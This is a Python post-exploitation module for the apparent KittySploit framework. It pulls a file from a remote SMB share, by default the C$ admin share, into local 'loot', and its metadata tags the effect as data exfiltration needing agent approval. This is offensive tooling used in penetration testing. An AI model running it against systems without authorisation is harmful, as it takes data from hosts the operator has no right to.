#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Download a remote file over an SMB session."""

import os

from kittysploit import *
from lib.protocols.smb.smb_session_mixin import SMBSessionMixin


class Module(Post, SMBSessionMixin):
    __info__ = {
        "name": "SMB Download File",
        "description": "Download a remote file from an SMB share to local loot",
        "author": "KittySploit Team",
        "session_type": SessionType.SMB,
        "tags": ["smb", "file", "loot", "post"],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "effects": ["data_exfiltration"],
            "produces": ["loot"],
        },
    }

    share = OptString("C$", "Remote share", True)
    remote_path = OptString("\\Windows\\Temp\\file.txt", "Remote file path on share", True)
    local_file = OptString("", "Local path (empty = output dir auto name)", False)

    def run(self):
        client = self.open_smb()
        share = str(self.share or "").strip().strip("\\")
        remote = str(self.remote_path or "").strip()
        if not remote.startswith("\\"):
            remote = "\\" + remote

        if self.local_file:
            local_path = os.path.abspath(str(self.local_file))
        else:
            name = remote.rsplit("\\", 1)[-1] or "smb_download.bin"
            if hasattr(self, "output_dir_path"):
                local_path = self.output_dir_path(f"smb/{name}")
            else:
                local_path = os.path.abspath(os.path.join("output", "smb", name))
        os.makedirs(os.path.dirname(local_path), exist_ok=True)

        if not client.get_file(share, remote, local_path):
            return False
        print_success(f"Saved {local_path}")
        return True